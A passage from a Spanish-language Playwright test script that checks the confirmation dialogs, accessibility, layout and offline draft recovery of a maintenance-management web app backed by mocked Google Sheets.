    check('Orden: sin errores de JS', pc.errs.length === 0 && cel.errs.length === 0, { pc: pc.errs.slice(0, 2), cel: cel.errs.slice(0, 2) });
    await cel.ctx.close();
  }
  {
    // Consistencia: la ventana de confirmación de la app (no la del
    // navegador), íconos de línea en vez de emojis y la escala corta de
    // tamaños de letra y radios.
    const ctx = await b.newContext({ viewport: { width: 1366, height: 900 }, timezoneId: 'America/Bogota' });
    await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
    await ctx.route('**/sheets/v4/**', sheetsEnMemoria().route);
    const p = await ctx.newPage();
    const errs = []; p.on('pageerror', e => errs.push(String(e)));
    await p.clock.install({ time: new Date('2026-10-16T09:15:00-05:00') });
    await p.goto(BASE, { waitUntil: 'load' });
    await p.waitForTimeout(500);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const out = {};
      document.getElementById('loginOverlay')?.remove();
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; operacionAutenticada = true; operacionActual = 'zipaquira';
      currentUser = { name: 'Ana Prueba', initials: 'AP', email: 'a@x' };
      _aplicarRolUI();
      let nativas = 0; window.confirm = () => { nativas++; return true; };
      let escrituras = 0; const asegurarOriginal = window.asegurarHoja;
      window.asegurarHoja = async (...a) => { escrituras++; return asegurarOriginal(...a); };
      allReportesSecadores = [{ Codigo: 'RS-1', Fecha: '2026-10-16', Hora: '6:00 a.m.', Secador: 'S', Tecnico: 'T', _row: 2 }];
      // Borrar un reporte: la ventana de la app, en rojo, con el foco en "Cancelar".
      let pendiente = eliminarReporteSecador('RS-1'); await espera(VENTANA_PAUSA_MS + 50);
      const ventana = document.querySelector('.confirmar-fondo .confirmar-ventana');
      out.ventana = !!ventana && ventana.classList.contains('peligro');
      out.textos = ventana ? [ventana.querySelector('.confirmar-titulo').textContent, ventana.querySelector('.confirmar-texto').textContent,
        ...[...ventana.querySelectorAll('.confirmar-botones .btn')].map(b => b.textContent + ':' + (b.classList.contains('btn-peligro') ? 'rojo' : 'otro'))].join(' | ') : '';
      out.focoCancelar = document.activeElement && document.activeElement.textContent === 'Cancelar';
      document.activeElement.click(); await pendiente;
      out.cancelarNoBorra = !document.querySelector('.confirmar-fondo') && escrituras === 0;
      // Escape también cancela.
      pendiente = eliminarReporteSecador('RS-1'); await espera(50);
      document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape', bubbles: true })); await pendiente;
      out.escapeCancela = !document.querySelector('.confirmar-fondo') && escrituras === 0;
      // Una pregunta normal: azul, con el foco en la acción, y "sí" devuelve true.
      const pregunta = confirmarAccion({ titulo: '¿Marcar este hallazgo como resuelto?', aceptar: 'Marcar como resuelto' }); await espera(VENTANA_PAUSA_MS + 50);
      out.normal = !document.querySelector('.confirmar-ventana').classList.contains('peligro')
        && document.activeElement.classList.contains('btn-primary') && document.activeElement.textContent === 'Marcar como resuelto';
      document.activeElement.click();
      out.respuestaSi = await pregunta;
      window.asegurarHoja = asegurarOriginal;

      // Ventana con campos (en vez de prompt()): eliminar una orden pide su número.
      let nativasPrompt = 0; window.prompt = () => { nativasPrompt++; return null; };
      let hojasBorradas = 0; window.eliminarFilasDondeCumple = async () => { hojasBorradas++; return 0; };
      allOrdenes = [{ id: 'OT-77', NumeroOrden: 'OT-77', Equipo: 'CA1', Title: 'Fuga', Estado: 'Pendiente' }];
      ordenDetalleId = 'OT-77';
      const escribir = (el, v) => { el.value = v; el.dispatchEvent(new Event('input', { bubbles: true })); };
      // Los botones de la ventana no responden en su primer medio segundo (doble clic).
      let borrar = eliminarOrdenCompleta(); await espera(VENTANA_PAUSA_MS + 50);
      let form = document.querySelector('.confirmar-fondo form.confirmar-ventana');
      out.eliminarOrden = form ? [form.querySelector('.confirmar-titulo').textContent, form.querySelector('label').textContent,
        form.querySelector('[data-respuesta="si"]').textContent, form.classList.contains('peligro') ? 'rojo' : 'otro',
        document.activeElement === form.querySelector('input') ? 'foco en el campo' : 'sin foco'].join(' | ') : '';
      escribir(form.querySelector('input'), 'OT-7');
      form.querySelector('[data-respuesta="si"]').click(); await espera(50);
      out.numeroMal = (document.querySelector('.confirmar-error')?.textContent || '') + ' | sigue abierta: ' + !!document.querySelector('.confirmar-fondo') + ' | borradas: ' + hojasBorradas;
      escribir(form.querySelector('input'), 'OT-77');
      out.errorSeLimpia = document.querySelector('.confirmar-error').textContent === '';
      form.querySelector('[data-respuesta="si"]').click(); await borrar;
      out.numeroBien = !document.querySelector('.confirmar-fondo') && hojasBorradas > 0 && !allOrdenes.some(o => o.NumeroOrden === 'OT-77');
      // Nuevo alcance: los tres datos en una sola ventana; Escape no crea nada.
      proyActual = 'PRY-001';
      let agregado = null; window._proyAgregarFila = async (tab, obj) => { agregado = obj; };
      let alcance = proyNuevoAlcance(); await espera(50);
      out.camposAlcance = [...document.querySelectorAll('.confirmar-campos label')].map(l => l.textContent).join(' | ');
      document.dispatchEvent(new KeyboardEvent('keydown', { key: 'Escape', bubbles: true })); await alcance;
      out.escapeNoCrea = !document.querySelector('.confirmar-fondo') && agregado === null;
      alcance = proyNuevoAlcance(); await espera(VENTANA_PAUSA_MS + 50);
      const [cNombre, cValor, cHoras] = document.querySelectorAll('.confirmar-campos input');
      document.querySelector('.confirmar-fondo [data-respuesta="si"]').click(); await espera(50);
      out.faltaNombre = document.querySelector('.confirmar-error')?.textContent || '';
      escribir(cNombre, 'Montaje de tubería'); escribir(cValor, '1.500.000'); escribir(cHoras, '120');
      document.querySelector('.confirmar-fondo [data-respuesta="si"]').click(); await alcance;
      out.alcance = agregado ? [agregado.Alcance, agregado.ValorContrato, agregado.HorasProgramadas].join(' | ') : '';
      out.nativas = nativas + nativasPrompt;

      // Sin emojis en pantalla: Reportes, el menú (banderas dibujadas) y las listas.
      const emoji = /\p{Extended_Pictographic}|[\u{1F1E6}-\u{1F1FF}]/u;
      const conEmoji = [];
      const revisar = nombre => { const t = document.body.innerText.match(new RegExp(emoji.source, 'gu')); if (t) conEmoji.push(nombre + ':' + t.join('')); };
      showPanel('cronograma'); await espera(300);
      cronMostrarSubTab('temporal'); await espera(500); revisar('temporal');
      renderSidebarOperaciones(); revisar('menu');
      out.banderas = document.querySelectorAll('#sidebarOperaciones svg.bandera').length;
      showPanel('novedades'); await espera(300); revisar('novedades');
      const opciones = [...document.querySelectorAll('option')].filter(o => emoji.test(o.textContent)).map(o => o.textContent);
      if (opciones.length) conEmoji.push('opciones:' + opciones.join(','));
      out.conEmoji = conEmoji;
      // El cronómetro lleva un ícono de línea, no un emoji.
      const chip = document.createElement('span'); chip.className = 'cron-timer'; chip.setAttribute('data-hora', '06:00'); document.body.appendChild(chip);
      _actualizarCronometrosCheckpoints();
      out.cronometro = !!chip.querySelector('svg.icono-txt') && /Tiempo agotado/.test(chip.textContent) && !emoji.test(chip.textContent);

      // Escala: los tamaños de letra y los radios escritos en la app son de la lista.
      const fuente = document.documentElement.outerHTML + [...document.querySelectorAll('script:not([src])')].map(s => s.textContent).join('\n');
      const LETRA = new Set(['10', '11', '12', '13', '14', '16', '18', '20', '22', '24', '26', '30', '64']);
      const RADIO = new Set(['2', '6', '8', '12', '20', '24', '999']);
      out.letraFuera = [...new Set([...fuente.matchAll(/font-size\s*:\s*(\d+(?:\.\d+)?)px/g)].map(m => m[1]).filter(v => !LETRA.has(v)))];
      out.radioFuera = [...new Set([...fuente.matchAll(/border-radius\s*:\s*(\d+(?:\.\d+)?)px/g)].map(m => m[1]).filter(v => !RADIO.has(v)))];
      return out;
    });
    check('Consistencia: borrar pregunta con la ventana de la app (título, explicación y "Eliminar reporte" en rojo; foco en Cancelar)',
      r.ventana && r.textos === '¿Eliminar este reporte de secador? | Esta acción no se puede deshacer. | Cancelar:otro | Eliminar reporte:rojo' && r.focoCancelar,
      { ventana: r.ventana, textos: r.textos, foco: r.focoCancelar });
    check('Consistencia: Cancelar y Escape no borran; una pregunta normal va en azul y "sí" sigue; nunca sale la ventanita del navegador',
      r.cancelarNoBorra && r.escapeCancela && r.normal && r.respuestaSi === true && r.nativas === 0, r);
    check('Consistencia: eliminar una orden pide su número en la ventana; si no coincide lo dice ahí y no borra',
      r.eliminarOrden === '¿Eliminar la orden OT-77? | Para confirmar, escribe el número de la orden | Eliminar orden | rojo | foco en el campo'
      && r.numeroMal === 'El número no coincide con el de la orden. | sigue abierta: true | borradas: 0' && r.errorSeLimpia && r.numeroBien,
      { eliminarOrden: r.eliminarOrden, numeroMal: r.numeroMal, errorSeLimpia: r.errorSeLimpia, numeroBien: r.numeroBien });
    check('Consistencia: nuevo alcance pide nombre, valor y horas en una sola ventana (Escape no crea nada; el nombre es obligatorio)',
      r.camposAlcance === 'Nombre del alcance (frente de obra) | Valor de contrato | Horas programadas' && r.escapeNoCrea
      && /^Escribe nombre del alcance/.test(r.faltaNombre) && r.alcance === 'Montaje de tubería | 1500000 | 120',
      { campos: r.camposAlcance, escape: r.escapeNoCrea, falta: r.faltaNombre, alcance: r.alcance });
    check('Consistencia: Reportes, menú, Novedades y listas sin emojis (banderas dibujadas, cronómetro con ícono)',
      r.conEmoji.length === 0 && r.banderas > 0 && r.cronometro, { conEmoji: r.conEmoji, banderas: r.banderas, cronometro: r.cronometro });
    check('Consistencia: tamaños de letra y radios solo de la escala', r.letraFuera.length === 0 && r.radioFuera.length === 0,
      { letra: r.letraFuera, radio: r.radioFuera });
    check('Consistencia: sin errores de JS', errs.length === 0, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // Inicio compacto (banner bajo, accesos directos arriba, mapa al final) y
    // encabezados de tarjeta claros.
    const ctx = await b.newContext({ viewport: { width: 1366, height: 900 }, timezoneId: 'America/Bogota' });
    await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
    await ctx.route('**/sheets/v4/**', sheetsEnMemoria().route);
    const p = await ctx.newPage();
    const errs = []; p.on('pageerror', e => errs.push(String(e)));
    await p.clock.install({ time: new Date('2026-10-16T14:20:00-05:00') });
    await p.goto(BASE, { waitUntil: 'load' });
    await p.waitForTimeout(500);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const out = {};
      document.getElementById('loginOverlay')?.remove();
      const accesos = document.getElementById('accesosInicio');
      operacionAutenticada = false; renderKpisInicio();
      const banner = document.querySelector('#panel-inicio .inicio-banner');
      out.sinOperacion = getComputedStyle(accesos).display + ' ' + getComputedStyle(document.getElementById('inicioTablero')).display;
      out.altoBanner = Math.round(banner.getBoundingClientRect().height);
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; operacionAutenticada = true; operacionActual = 'zipaquira';
      currentUser = { name: 'Ana Prueba', initials: 'AP', email: 'a@x' }; _aplicarRolUI();
      allOrdenes = [{ id: 'P1', NumeroOrden: 'OT-P1', Estado: 'Pendiente', Title: 'x' }, { id: 'C1', NumeroOrden: 'OT-C1', Estado: 'Cerrada', Title: 'y' }];
      showPanel('inicio'); renderKpisInicio(); await espera(50);
      const vis = el => !!el && getComputedStyle(el).display !== 'none';
      out.accesos = [...accesos.querySelectorAll('.acceso-inicio')].filter(vis).map(b => b.innerText.replace(/\s+/g, ' ').trim());
      const panel = document.getElementById('panel-inicio');
      const pos = el => [...panel.querySelectorAll('*')].indexOf(el);
      const tarjetas = [...panel.querySelectorAll(':scope > .card')];
      const titulo = c => c.querySelector('.card-head').textContent.trim();
      out.orden = ['saludoInicio', 'accesosInicio', 'kpisInicio'].map(id => pos(document.getElementById(id))).every((v, i, a) => i === 0 || v > a[i - 1])
        && tarjetas.map(titulo).join(' > ') === 'Tratamiento de datos > Dónde operamos';
      out.botonesViejos = /Ir a Órdenes Pendientes|Ver Dashboard/.test(panel.innerText);
      out.bannerAdentro = banner.getBoundingClientRect().height;
      out.turno = document.getElementById('accesoReporteBtn').innerText.replace(/\s+/g, ' ').trim();
      usuarioRol = 'operario'; _aplicarRolUI();
      out.nuevaOperario = vis(accesos.querySelector('[data-onclick="showPanel(\'nueva\')"]'));
      usuarioRol = 'admin'; _aplicarRolUI();
      // Encabezados claros: fondo suave, texto azul y línea de color.
      const cabeza = getComputedStyle(panel.querySelector('.card-head'));
      out.encabezado = [cabeza.backgroundColor, cabeza.color, cabeza.borderBottomStyle + ' ' + cabeza.borderBottomColor].join(' | ');
      allOrdenes = [{ id: 'D1', NumeroOrden: 'OT-D1', Estado: 'Pendiente', Title: 'Fuga', Equipo: 'CA1' }];
      await verDetalle('D1'); await espera(200);
      const seccion = getComputedStyle(document.querySelector('#panel-detalle .detail-section-title'));
      out.seccionDetalle = [seccion.backgroundColor, seccion.color].join(' | ');
      return out;
    });
    check('Inicio: accesos directos (reporte de la hora con su ventana, pendientes y nueva orden) solo con una operación abierta',
      r.sinOperacion === 'none none' && /^Reporte de esta hora Turno 2 · Viernes 16\/10 Ventana 14:00 – 15:00/.test(r.turno) && JSON.stringify(r.accesos) === JSON.stringify(['Mis pendientes 1 orden por ejecutar', 'Nueva orden Crear una orden de trabajo'])
      && r.nuevaOperario === false, { sinOperacion: r.sinOperacion, turno: r.turno, accesos: r.accesos, nuevaOperario: r.nuevaOperario });
    check('Inicio: el banner, solo antes de entrar a una sede y bajo; accesos antes de los indicadores y el mapa al final', r.orden && !r.botonesViejos && r.altoBanner > 0 && r.altoBanner <= 90 && r.bannerAdentro === 0,
      { orden: r.orden, bannerAdentro: r.bannerAdentro, botonesViejos: r.botonesViejos, altoBanner: r.altoBanner });
    check('Encabezados de tarjeta claros (fondo suave, texto azul, línea de color), también las secciones del detalle',
      r.encabezado === 'rgb(242, 245, 249) | rgb(2, 69, 122) | solid rgb(1, 138, 190)' && r.seccionDetalle === 'rgba(0, 0, 0, 0) | rgb(2, 69, 122)',
      { encabezado: r.encabezado, seccion: r.seccionDetalle });
    check('Inicio y encabezados: sin errores de JS', errs.length === 0, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // Las ventanas de la app con el mouse de verdad: el segundo clic de un
    // doble clic no las cierra ni las confirma, y seleccionar el texto de un
    // campo arrastrando hasta el fondo no las cierra.
    const ctx = await b.newContext({ viewport: { width: 1366, height: 900 } });
    await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
    const p = await ctx.newPage();
    const errs = []; p.on('pageerror', e => errs.push(String(e)));
    await p.goto(BASE, { waitUntil: 'load' });
    await p.waitForTimeout(500);
    await p.evaluate(() => {
      document.getElementById('loginOverlay')?.remove();
      window._respuesta = 'sin abrir';
      const boton = document.createElement('button');
      boton.id = 'abreVentana'; boton.textContent = 'Eliminar';
      boton.style.cssText = 'position:fixed;left:30px;bottom:30px;z-index:8000;padding:10px';
      boton.onclick = async () => {
        window._respuesta = 'abierta';
        window._respuesta = String(await confirmarAccion({ titulo: '¿Eliminar este reporte?', aceptar: 'Eliminar reporte', peligro: true }));
      };
      document.body.appendChild(boton);
    });
    const abiertas = () => p.locator('.confirmar-fondo').count();
    const respuesta = () => p.evaluate(() => window._respuesta);
    const out = {};
    // Doble clic lejos de la ventana: sigue abierta; después de la pausa, Cancelar responde.
    await p.dblclick('#abreVentana'); await p.waitForTimeout(150);
    out.lejos = (await abiertas()) + ' ' + (await respuesta());
    await p.waitForTimeout(600);
    await p.click('.confirmar-fondo [data-respuesta="no"]'); await p.waitForTimeout(50);
    out.cancelarDespues = await respuesta();
    // El botón justo donde aparece "Eliminar reporte": el segundo clic no confirma.
    await p.click('#abreVentana'); await p.waitForTimeout(100);
    const caja = await p.locator('.confirmar-fondo [data-respuesta="si"]').boundingBox();
    await p.keyboard.press('Escape'); await p.waitForTimeout(50);
    await p.evaluate(c => Object.assign(document.getElementById('abreVentana').style,
      { left: c.x + 'px', top: c.y + 'px', bottom: '', width: c.width + 'px', height: c.height + 'px' }), caja);
    await p.dblclick('#abreVentana'); await p.waitForTimeout(150);
    out.encima = (await abiertas()) + ' ' + (await respuesta());
    await p.keyboard.press('Escape'); await p.waitForTimeout(50);
    // Arrastrar desde el campo hasta el fondo; luego tocar afuera sí cancela.
    await p.evaluate(() => {
      window._datos = 'pendiente';
      pedirDatos({ titulo: 'Nombre del proyecto', campos: [{ nombre: 'n', etiqueta: 'Nombre', valor: 'Ampliación de planta' }] })
        .then(d => { window._datos = JSON.stringify(d); });
    });
    await p.waitForTimeout(600);
    const campo = await p.locator('.confirmar-campos input').boundingBox();
    await p.mouse.move(campo.x + campo.width - 4, campo.y + campo.height / 2); await p.mouse.down();
    await p.mouse.move(10, campo.y + campo.height / 2, { steps: 6 }); await p.mouse.up(); await p.waitForTimeout(100);
    out.arrastre = [await abiertas(), await p.evaluate(() => window._datos), await p.inputValue('.confirmar-campos input')].join(' | ');
    await p.mouse.click(10, 10); await p.waitForTimeout(100);
    out.afuera = (await abiertas()) + ' ' + (await p.evaluate(() => window._datos));
    // La clave de sede: el doble clic sobre la sede no cierra su ventana.
    await p.evaluate(() => {
      window._clave = 'pendiente';
      const b = document.getElementById('abreVentana');
      b.onclick = async () => { window._clave = String(await _pedirClaveSede('Zipaquirá')); };
      Object.assign(b.style, { left: '30px', top: '', bottom: '30px', width: '', height: '' });
    });
    await p.dblclick('#abreVentana'); await p.waitForTimeout(150);
    out.clave = (await p.locator('#claveSedeInput').count()) + ' ' + (await p.evaluate(() => window._clave));
    await p.keyboard.press('Escape'); await p.waitForTimeout(50);
    out.claveEscape = await p.evaluate(() => window._clave);
    check('Ventanas: un doble clic no las cierra ni confirma (ni con el botón justo debajo de "Eliminar"); después de la pausa responden',
      out.lejos === '1 abierta' && out.cancelarDespues === 'false' && out.encima === '1 abierta', out);
    check('Ventanas: arrastrar desde un campo hasta el fondo no la cierra ni borra lo escrito; tocar afuera sí cancela',
      out.arrastre === '1 | pendiente | Ampliación de planta' && out.afuera === '0 null', out);
    check('Ventanas: la clave de sede tampoco se cierra con un doble clic', out.clave === '1 pendiente' && out.claveEscape === 'null', out);
    check('Ventanas: sin errores de JS', errs.length === 0, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // Auditoría A8: las ventanas armadas a mano (ver un reporte o una
    // entrega, una novedad, marcar una actividad, la clave de la sede…) se
    // usan con el teclado y un lector de pantalla: dicen que son una ventana
    // y cómo se llaman, el foco entra, Tab no se sale, Escape las cierra como
    // su ✕ o su Cancelar (y avisa a quien la abrió) y el foco vuelve.
    const ctx = await b.newContext({ viewport: { width: 1366, height: 800 } });
    await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
    await ctx.route('**/sheets/v4/**', sheetsEnMemoria().route);
    const p = await ctx.newPage();
    const errs = []; p.on('pageerror', e => errs.push(String(e)));
    await p.goto(BASE, { waitUntil: 'load' });
    await p.waitForTimeout(500);
    await p.evaluate(async () => {
      document.getElementById('loginOverlay')?.remove();
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira'; operacionAutenticada = true;
      try { _aplicarRolUI(); renderSidebarOperaciones(); } catch (_) {}
      await showPanel('inicio');
      const b = document.createElement('button'); b.id = 'abridorPrueba'; b.textContent = 'Abrir';
      document.querySelector('.panel.active').prepend(b);
    });
    const casos = [
      ['reporte', 'zipaquira', `_verReporteTecnico({ ...REPORTES_TECNICOS_DEF.compresores, lista: () => [{ Codigo: 'RC-0001', Fecha: '2026-12-01', Hora: '08:00', Compresor: 'Compresor de Baja Presión #1', Tecnico: 'Ana' }] }, 'RC-0001')`],
      ['entrega de sala', 'zipaquira2', `allEntregasSala.push({ Codigo: 'ES-0001', Fecha: '2026-12-01', Turno: 'Día', Entrega: 'Ana', Recibe: 'Luis' }); verEntregaSala('ES-0001')`],
      ['entrega de turno', 'zipaquira', `allEntregasTurno.push({ Codigo: 'ET-0001', Fecha: '2026-12-01', Turno: 'Día', Entrega: 'Ana', Recibe: 'Luis' }); verEntregaTurno('ET-0001')`],
      ['herramienta', 'zipaquira', `allInventarioHerramientaReg.push({ FechaHora: '2026-12-01 08:00', Fecha: '2026-12-01', Turno: 'Día', Completo: 'SI', RegistradoPor: 'Ana' }); verInventarioInvh('2026-12-01 08:00')`],
      ['novedad', 'zipaquira', `abrirModalNovedad()`],
      ['no realizada', 'zipaquira', `abrirModalNoRealizadaCronograma('A1', 'T1', '2026-12-01')`],
      ['marcar actividad', 'zipaquira', `const c = document.createElement('input'); c.type = 'checkbox'; c.id = 'casillaPrueba'; c.checked = true; document.body.appendChild(c); abrirModalMarcarCronograma(c, 'A1', 'T1', '2026-12-01')`],
      ['capacidad', 'zipaquira', `abrirCapacidadHojas()`],
      ['equipos', 'antioquia', `abrirEquiposEmpresas()`],
      ['scripts de fotos', 'zipaquira', `revisarScriptsFotos()`],
      ['clave de sede', 'zipaquira', `window._clave = 'pendiente'; _pedirClaveSede('Sede de prueba').then(v => { window._clave = String(v); })`],
    ];
    const malas = [];
    for (const [nombre, sede, abrir] of casos) {
      await p.evaluate(s => { operacionActual = s; GOOGLE_CONFIG.spreadsheetId = OPERACIONES[s].spreadsheetId; document.getElementById('abridorPrueba').focus(); }, sede);
      await p.evaluate(`(() => { ${abrir}; })(); 0`);
      await p.waitForTimeout(400);
      const m = await p.evaluate(() => {
        const fondo = _ventanaAbierta(); window.__fondo = fondo;
        if (!fondo) return null;
        const dlg = fondo.querySelector('[role=dialog]');
        const ids = (dlg?.getAttribute('aria-labelledby') || '').split(' ').filter(Boolean);
        const x = [...fondo.querySelectorAll('*')].find(el => /^[✕×]$/.test(el.textContent.trim()) && !el.children.length);
        return { modal: dlg?.getAttribute('aria-modal'), nombre: dlg?.getAttribute('aria-label') || ids.map(id => document.getElementById(id)?.textContent || '').join(' ').trim(),
          foco: fondo.contains(document.activeElement), equis: x ? x.tagName : '' };
      });
      if (!m) { malas.push(nombre + ': no abrió'); continue; }
      let fuera = 0;
      for (let i = 0; i < 8; i++) { await p.keyboard.press(i % 3 === 2 ? 'Shift+Tab' : 'Tab'); if (!(await p.evaluate(() => window.__fondo.contains(document.activeElement)))) fuera++; }
      await p.keyboard.press('Escape'); await p.waitForTimeout(150);
      const fin = await p.evaluate(() => ({ cerrada: !window.__fondo.isConnected, foco: document.activeElement?.id }));
      const fallas = [m.modal !== 'true' && 'sin aria-modal', !m.nombre && 'sin nombre', !m.foco && 'el foco no entra',
        m.equis && m.equis !== 'BUTTON' && 'la ✕ no es botón', fuera && `Tab se salió ${fuera} veces`,
        !fin.cerrada && 'Escape no la cierra', fin.cerrada && fin.foco !== 'abridorPrueba' && 'el foco no vuelve'].filter(Boolean);
      if (fallas.length) malas.push(nombre + ': ' + fallas.join(', '));
    }
    // Quien la abrió se entera del cierre con Escape: la casilla se desmarca y la clave responde null.
    const avisados = await p.evaluate(() => [document.getElementById('casillaPrueba').checked, window._clave].join(' '));
    // La de sesión vencida es un aviso que pide volver a entrar: Escape no la quita.
    const sesion = await p.evaluate(async () => {
      document.getElementById('abridorPrueba').focus();
      mostrarModalSesionExpirada();
      const caja = document.querySelector('#modalSesionExpirada [role=alertdialog]');
      return { rol: !!caja, nombre: caja && document.getElementById(caja.getAttribute('aria-labelledby'))?.textContent, foco: caja?.contains(document.activeElement) };
    });
    await p.keyboard.press('Escape'); await p.waitForTimeout(150);
    sesion.sigue = await p.evaluate(() => !!document.getElementById('modalSesionExpirada'));
    check('Ventanas (A8): las armadas a mano dicen qué son y cómo se llaman, el foco entra, Tab no se sale, Escape cierra y el foco vuelve',
      malas.length === 0, malas);
    check('Ventanas (A8): cerrar con Escape avisa a quien la abrió (desmarca la actividad, la clave responde null)', avisados === 'false null', avisados);
    check('Ventanas (A8): la de sesión vencida es un aviso con nombre y foco, y Escape no la quita',
      sesion.rol && sesion.nombre === 'Tu sesión expiró' && sesion.foco && sesion.sigue, sesion);
    check('Ventanas (A8): sin errores de JS', errs.length === 0, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // iPhone: un reporte a medias no se pierde. Antes una petición sin
    // respuesta dejaba "Guardando..." para siempre y el botón muerto; lo
    // escrito se perdía al recargar, al vencer la sesión o al ir a otra
    // pestaña o sección y volver.
    const { devices } = require('playwright');
    const texto = 'Compresor CB1 con fuga de aceite por el visor; queda pendiente cambio de empaque.';
    const preparar = async (p, email = 'ana@x') => {
      await p.goto(BASE, { waitUntil: 'load' }); await p.waitForTimeout(400);
      await p.evaluate(e => {
        document.getElementById('loginOverlay')?.remove();
        googleAccessToken = 'SESS.x'; usuarioRol = 'operario'; currentUser = { name: 'Ana Prueba', email: e, initials: 'AP' };
        operacionActual = 'zipaquira'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
        try { sessionStorage.setItem('gToken', 'SESS.x'); sessionStorage.setItem('gUser', JSON.stringify(currentUser)); sessionStorage.setItem('operacionAutenticada', 'zipaquira'); } catch (_) {}
        _aplicarRolUI(); renderSidebarOperaciones();
        // Topes cortos para no esperar 45 segundos en la prueba.
        TOPES_PROXY_MS.lectura = 2500; TOPES_PROXY_MS.escritura = 2000;
      }, email);
    };
    const ctx = await b.newContext({ ...devices['iPhone 13'], timezoneId: 'America/Bogota' });
    await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
    const fake = sheetsEnMemoria();
    await ctx.route('**/sheets/v4/**', fake.route);
    const p = await ctx.newPage();
    const errs = []; p.on('pageerror', e => errs.push(String(e).slice(0, 200)));
    p.on('dialog', d => d.dismiss());
    const msg = () => p.evaluate(() => document.getElementById('et_msg').textContent.trim());
    const filas = async () => Math.max(0, fake.hoja(await p.evaluate(() => GOOGLE_CONFIG.spreadsheetId), 'EntregaTurno').length - 1);
    const guardar = 'button[data-onclick="guardarEntregaTurno()"]';
    const claves = () => p.evaluate(() => Object.keys(localStorage).filter(k => k.startsWith('borradorReporte:')));

    // 1. Sin señal al abrir Reportes (la lectura de encabezados no responde)
    //    y al guardar (la escritura no responde): pasado el tope el botón
    //    vuelve a servir y lo escrito sigue ahí.
    let colgar = true;
    await p.route('**/sheets/v4/**', route => {
      const u = decodeURIComponent(route.request().url());
      if (colgar && (/EntregaTurno!1:1/.test(u) || /EntregaTurno!A:[A-Z]+:append/.test(u))) return; // nunca responde
      return route.fallback();
    });
    await preparar(p);
    await p.evaluate(() => showPanel('cronograma')); await p.click('#cronAtajoEntrega');
    await p.waitForTimeout(800);
    await p.fill('#et_novedadesTurno', texto);
    await p.click(guardar);
    await p.waitForTimeout(300);
    await p.click(guardar); // segundo toque mientras espera
    const avisoEspera = await p.evaluate(() => document.getElementById('avisos')?.textContent || '');
    await p.waitForTimeout(6000);
    const r1 = { msg: await msg(), texto: await p.inputValue('#et_novedadesTurno'), filas: await filas() };
    colgar = false; // vuelve la señal
    await p.click(guardar);
    await p.waitForTimeout(2500);
    r1.msgDespues = await msg(); r1.filasDespues = await filas(); r1.borradores = await claves();
    r1.textoDespues = await p.inputValue('#et_novedadesTurno');
    check('iPhone: sin respuesta de Google, "Guardando..." termina, dice que no hubo respuesta y lo escrito sigue ahí',
      /Sin respuesta: Google no respondió/.test(r1.msg) && /sigue aquí/.test(r1.msg) && r1.texto === texto && r1.filas === 0, r1);
    check('iPhone: un segundo toque mientras guarda avisa que espere (no guarda dos veces)', /Todavía se está procesando/.test(avisoEspera), avisoEspera);
    check('iPhone: después de la falta de señal, Guardar vuelve a servir, guarda una fila y borra el borrador',
      /guardada correctamente/.test(r1.msgDespues) && r1.filasDespues === 1 && r1.borradores.length === 0 && r1.textoDespues === '', r1);
    await p.unroute('**/sheets/v4/**');

    // 2. Ir a Inicio y volver, o mirar otra pestaña de Reportes y volver:
    //    lo escrito sigue ahí (entrega de turno y compresores).
    await p.fill('#et_novedadesTurno', texto);
    await p.evaluate(() => showPanel('inicio'));
    await p.waitForTimeout(400);
    await p.evaluate(() => showPanel('cronograma')); await p.click('#cronAtajoEntrega');
    await p.waitForTimeout(1200);
    const r2 = { entrega: await p.inputValue('#et_novedadesTurno'), aviso: await p.evaluate(() => !!document.querySelector('.borrador-aviso')) };
    const compresor = await p.evaluate(async () => {
      cronMostrarSubTab('compresores'); await new Promise(x => setTimeout(x, 900));
      const sel = document.getElementById('rc_compresor');
      const op = [...sel.options].find(o => o.value);
      if (!op) return '';
      sel.value = op.value; sel.dispatchEvent(new Event('change', { bubbles: true }));
      await new Promise(x => setTimeout(x, 300));
      return op.value;
    });
    const ids = await p.evaluate(() => [...document.querySelectorAll('#cronSub-compresores .card-body input[inputmode]')].filter(i => i.offsetParent && !i.value).slice(0, 4).map(i => i.id));
    for (const [k, id] of ids.entries()) await p.fill('[id="' + id + '"]', String(11 + k));
    await p.evaluate(async () => { cronMostrarSubTab('dashboard'); await new Promise(x => setTimeout(x, 500)); cronMostrarSubTab('compresores'); await new Promise(x => setTimeout(x, 1200)); });
    r2.compresor = compresor; r2.ids = ids;
    r2.compresorDespues = await p.inputValue('#rc_compresor');
    r2.valoresDespues = await p.evaluate(ids => ids.map(id => document.getElementById(id)?.value || ''), ids);
    check('iPhone: la entrega de turno sigue escrita después de ir a Inicio y volver (sin aviso de recuperado)', r2.entrega === texto && !r2.aviso, r2);
    check('iPhone: el reporte de compresores sigue con su equipo y sus mediciones después de mirar el Dashboard',
      !!compresor && ids.length > 0 && r2.compresorDespues === compresor && r2.valoresDespues.join(',') === ids.map((_, k) => String(11 + k)).join(','), r2);

    // 3. La app se recarga (o el iPhone la cierra): vuelve lo escrito, con
    //    el aviso y la opción de descartarlo. Otra persona no lo ve.
    await p.waitForTimeout(600); // la copia en el celular se escribe a los 400 ms
    await preparar(p, 'otro@x');
